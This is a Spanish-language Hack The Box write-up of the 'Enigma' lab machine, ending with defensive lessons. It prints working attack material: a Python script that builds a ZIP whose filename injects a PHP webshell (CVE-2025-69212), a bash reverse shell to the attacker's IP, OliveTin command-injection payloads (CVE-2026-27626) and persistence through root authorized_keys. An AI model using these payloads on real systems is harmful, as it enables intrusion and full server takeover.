# Writeup: Enigma (Hack The Box)

* **Plataforma:** Hack The Box
* **Sistema Operativo:** Linux
* **Vector Principal:** Exposición NFS, Reutilización de Credenciales, Command Injection en OpenSTAManager (`CVE-2025-69212`) y OliveTin (`CVE-2026-27626`)

> **Disclaimer:** Este writeup ha sido creado con fines estrictamente educativos y para documentar mi proceso de aprendizaje en entornos de laboratorio controlados (CTF). No me hago responsable del uso indebido de esta información.

---

## Resumen Ejecutivo

La máquina **Enigma** presenta una cadena de ataque realista basada en malas prácticas de gestión de archivos y credenciales. El acceso inicial parte de una exportación **NFS** mal configurada que expone un documento de incorporación con credenciales de correo. Mediante la reutilización de contraseñas entre cuentas de usuario se accede a un buzón secundario donde se localizan credenciales administrativas para **OpenSTAManager 2.9.8**, versión vulnerable a inyección de comandos (`CVE-2025-69212`) al procesar archivos `.p7m` dentro de un ZIP. Tras obtener una *reverse shell* como `www-data`, se extraen credenciales de la base de datos y se recupera la contraseña del usuario local `haris`. Finalmente, mediante *port forwarding* por SSH, se accede a una instancia local de **OliveTin 3000.10.0** vulnerable a inyección de comandos (`CVE-2026-27626`), logrando ejecución remota como `root`.

---

## Fase 1: Reconocimiento y Enumeración

### 1. Escaneo de puertos y servicios
Comenzamos ejecutando un escaneo completo con `nmap` sobre la dirección objetivo `10.129.239.191`:

```bash
nmap -sC -sV -Pn -n -T4 -p- 10.129.239.191
```

El escaneo revela varios servicios expuestos: SSH (22), HTTP (80), servicios de correo POP3/IMAP (110, 143, 993, 995), RPCbind (111) y NFS (2049).

<img width="649" height="799" alt="image" src="https://github.com/user-attachments/assets/e43d5c1d-b074-49e2-b892-cc1392402126" />

<img width="1086" height="383" alt="image" src="https://github.com/user-attachments/assets/80deb8ca-41db-4536-9cf2-05e43667a597" />

Añadimos los dominios y subdominios virtuales identificados a nuestro archivo /etc/hosts:

```bash
echo "10.129.239.191 enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts
```

<img width="601" height="131" alt="image" src="https://github.com/user-attachments/assets/d535abeb-1952-4b56-aca5-87d0fd3e58f0" />

### 2. Enumeración y montaje de NFS
Al detectar rpcbind y nfs, consultamos las carpetas compartidas exportadas por el servidor:

```bash
showmount -e 10.129.239.191
```

Identificamos la exportación /srv/nfs/onboarding accesible sin restricciones. Creamos un directorio local y montamos el recurso:

```bash
mkdir target-NFS
sudo mount -t nfs 10.129.239.191:/ ./target-NFS -o nolock
cd target-NFS
tree .
```

Dentro encontramos el archivo New_Employee_Access.pdf.

<img width="778" height="480" alt="image" src="https://github.com/user-attachments/assets/03bdf6b6-3861-4859-b686-74dd790e82fb" />

Al abrir el documento PDF, obtenemos las credenciales iniciales de correo electrónico del empleado kevin para el servicio http://mail001.enigma.htb.

<img width="842" height="460" alt="image" src="https://github.com/user-attachments/assets/2a58fb82-d9cf-44ac-ae59-665952b12045" />

---

## Fase 2: Enumeración de Correo y Reutilización de Credenciales
Accedemos al webmail (http://mail001.enigma.htb) con las credenciales de kevin. En su bandeja de entrada encontramos un correo de bienvenida enviado por sarah@enigma.htb (departamento de Cuentas).

<img width="1168" height="791" alt="image" src="https://github.com/user-attachments/assets/d6d5e146-f8c3-4141-8431-0c3d821fd0ce" />

Comprobamos si existe reutilización de contraseñas probando la clave de kevin con el usuario sarah a través del servicio POP3 (puerto 110):

```bash
nc 10.129.239.191 110
```
```plaintext
USER sarah
PASS <contraseña_obtenida_en_pdf>
LIST
RETR 1
```
La autenticación es exitosa y al leer el mensaje (RETR 1) encontramos un correo de soporte técnico con la URL y credenciales administrativas para acceder a la plataforma OpenSTAManager en http://support_001.enigma.htb.

<img width="602" height="363" alt="image" src="https://github.com/user-attachments/assets/f409a438-aae8-44ad-9659-08e521ef40b4" />

<img width="1202" height="629" alt="image" src="https://github.com/user-attachments/assets/a1f0330a-a471-4e0d-a701-8ce406b6271a" />

---

## Fase 3: Explotación Web (OpenSTAManager - CVE-2025-69212)
Iniciamos sesión en http://support_001.enigma.htb con las credenciales obtenidas. En la esquina inferior derecha confirmamos que la aplicación corre la versión OpenSTAManager 2.9.8.

<img width="1504" height="699" alt="image" src="https://github.com/user-attachments/assets/065b442a-5287-48f1-a518-1f0f3d0b7575" />

Esta versión es vulnerable a CVE-2025-69212, una inyección de comandos del sistema operativo que ocurre cuando la función autenticada de importación procesa archivos .p7m dentro de un archivo .zip sin sanitizar el nombre del archivo.

### 1. Creación del payload ZIP malicioso
Preparamos un pequeño script en Python para generar exploit.zip con un nombre de archivo manipulado que escriba una webshell PHP (SHELL.php) en el directorio files/:

```python
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

<img width="1105" height="354" alt="image" src="https://github.com/user-attachments/assets/a658b9f8-49c4-4ab5-b2bd-90af7bac1479" />

### 2. Envío autenticado y Reverse Shell
Autenticamos nuestra sesión con curl guardando la cookie y enviamos el paquete malicioso al endpoint de importación (actions.php):

```bash
curl -c /tmp/cj.txt -X POST 'http://support_001.enigma.htb/index.php' \
  -d 'op=login&username=admin&password=<contraseña_admin>'

curl -b /tmp/cj.txt -X POST 'http://support_001.enigma.htb/actions.php' \
  -F 'op=save' \
  -F 'id_module=14' \
  -F 'id_plugin=21' \
  -F 'file=@exploit.zip'
```

<img width="1074" height="164" alt="image" src="https://github.com/user-attachments/assets/eb684739-0cbd-4d18-af79-90d7261e59e9" />

Iniciamos un listener en nuestra máquina atacante:

```bash
nc -lvnp 4444
```
<img width="713" height="91" alt="image" src="https://github.com/user-attachments/assets/d2b48e21-05e2-4719-b826-2c1bbc3fbf47" />

Ejecutamos una reverse shell en Bash invocando nuestra webshell recién creada:
```bash
curl 'http://support_001.enigma.htb/files/SHELL.php?c=bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/<TU_IP>/4444%200%3E%261%22'
```
<img width="1562" height="53" alt="image" src="https://github.com/user-attachments/assets/91c96933-8b14-4525-9b35-a367c9eb5a57" />

Recibimos la conexión entrante obteniendo acceso al servidor como el usuario www-data:

<img width="705" height="796" alt="image" src="https://github.com/user-attachments/assets/2e5fe59b-8e16-4994-931b-818fafb361e9" />

---

## Fase 4: Movimiento Lateral (Acceso como haris)
Como www-data, inspeccionamos el archivo de configuración de OpenSTAManager (/var/www/html/openstamanager/config.inc.php) y extraemos las credenciales de conexión a la base de datos MySQL (openstamanager).

<img width="972" height="367" alt="image" src="https://github.com/user-attachments/assets/b02768d1-b239-4a17-b3e0-2a56f53f51ff" />

Consultamos la tabla zz_users para extraer los usuarios y hashes almacenados:

```bash
mysql -u brollin -p'<contraseña_db>' openstamanager -e "SELECT username, password FROM zz_users;"
```
Obtenemos el hash bcrypt ($2y$...) perteneciente al usuario haris.

<img width="1146" height="119" alt="image" src="https://github.com/user-attachments/assets/3d90b2d5-2c33-4697-be6a-ae77906e9056" />

Guardamos el hash en un archivo local (haris.hash) y lanzamos un ataque de diccionario con Hashcat (modo 3200 para bcrypt):

```bash
hashcat -m 3200 haris.hash /usr/share/wordlists/rockyou.txt
```

<img width="1216" height="120" alt="image" src="https://github.com/user-attachments/assets/bc862101-a55c-41a5-88fd-a0c3eb308c9b" />

Con la contraseña recuperada, cambiamos al usuario haris en la terminal:

```bash
su haris
```

<img width="993" height="153" alt="image" src="https://github.com/user-attachments/assets/91822b34-e33a-438f-b8c5-99820f2863e6" />

Para estabilizar nuestro acceso, generamos un par de claves SSH (Ed25519), añadimos la clave pública a ~/.ssh/authorized_keys con permisos 600 y transferimos la clave privada a nuestra máquina atacante para conectarnos directamente por SSH:

```bash
ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ''
cat ~/.ssh/id_ed25519.pub >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```
<img width="1147" height="708" alt="image" src="https://github.com/user-attachments/assets/bd8cfd5c-4a88-40ca-9f4a-8ce452a50b54" />

<img width="1181" height="346" alt="image" src="https://github.com/user-attachments/assets/66a66588-ea91-43cd-9661-6d8ec1ce452b" />

```bash
ssh -i id_rsa haris@10.129.239.191
```

<img width="1134" height="311" alt="image" src="https://github.com/user-attachments/assets/16fc64aa-0605-4f12-b9e2-eb66100193e8" />

---

## Fase 5: Escalada de Privilegios (OliveTin - CVE-2026-27626)
### 1. Enumeración interna y Port Forwarding
Desde la sesión de haris, enumeramos los puertos internos en escucha y detectamos un servicio corriendo localmente en 127.0.0.1:1337:

```bash
ss -tlnp
```

<img width="1369" height="591" alt="image" src="https://github.com/user-attachments/assets/47dc05d0-1289-43d1-ace4-a434170e478f" />

<img width="587" height="79" alt="image" src="https://github.com/user-attachments/assets/423cce99-0c79-45f5-ba31-b5851156ab66" />

Creamos un túnel local mediante SSH para redirigir el puerto 1337 hacia nuestra máquina:

```bash
ssh -i id_rsa -L 1337:localhost:1337 haris@10.129.239.191 -N
```

<img width="1254" height="134" alt="image" src="https://github.com/user-attachments/assets/5233812b-49f6-4e6c-80b0-19755cbb5b99" />

Al abrir http://localhost:1337 en el navegador, accedemos a la interfaz web de OliveTin 3000.10.0, una herramienta que permite ejecutar acciones administrativas predefinidas mediante botones web.

<img width="1111" height="515" alt="image" src="https://github.com/user-attachments/assets/e9b1193d-0762-4459-b3ee-285db9c47f25" />

### 2. Command Injection como root
OliveTin 3000.10.0 es vulnerable a CVE-2026-27626, permitiendo inyectar comandos del sistema operativo en los parámetros de ejecución de sus acciones.

Seleccionamos la acción Backup Database e inyectamos el siguiente payload en el campo db_pass para comprobar bajo qué usuario se ejecutan los comandos:

```plaintext
x'; id; #
```
La salida devuelve uid=0(root) gid=0(root) groups=0(root), confirmando ejecución de comandos con máximos privilegios.

<img width="1109" height="411" alt="image" src="https://github.com/user-attachments/assets/91197307-ac7a-40b5-82b9-05f275dd854a" />

Aprovechamos este mismo vector para inyectar nuestra clave pública SSH dentro del archivo /root/.ssh/authorized_keys:

```plaintext
x'; echo "<CLAVE_PUBLICA_SSH>" >> /root/.ssh/authorized_keys; #
```

<img width="1363" height="628" alt="image" src="https://github.com/user-attachments/assets/87fe93ec-3682-4e0d-b879-27128020c7af" />

<img width="779" height="414" alt="image" src="https://github.com/user-attachments/assets/4bdbdb92-6c73-4f14-bc74-02337fb019f2" />

Finalmente, nos conectamos vía SSH directamente como root:

```bash
ssh -i id_rsa root@10.129.239.191
```

<img width="1081" height="332" alt="image" src="https://github.com/user-attachments/assets/1dd283ea-a24f-4404-a600-a4b21290dc96" />

---

## Lecciones Aprendidas
* **Seguridad en recursos compartidos (NFS): Exponer exportaciones NFS sin restricciones de red ni control de acceso permite a cualquier atacante montar el sistema de archivos y extraer documentos sensibles.**

* **Higiene de credenciales: La reutilización de contraseñas entre cuentas y el envío de credenciales administrativas en texto claro por correo electrónico permiten escalar rápidamente un compromiso inicial hacia servicios críticos.**

* **Sanitización de entradas en aplicaciones web: Tanto el procesamiento de nombres de archivo en OpenSTAManager (CVE-2025-69212) como los parámetros de ejecución en OliveTin (CVE-2026-27626) demuestran el riesgo crítico de pasar entradas de usuario directamente a intérpretes de comandos sin validación estricta ni parametrización.**

* **Principio de menor privilegio: Ejecutar herramientas de automatización como OliveTin bajo el usuario root convierte cualquier vulnerabilidad en la aplicación en un compromiso total del servidor.**
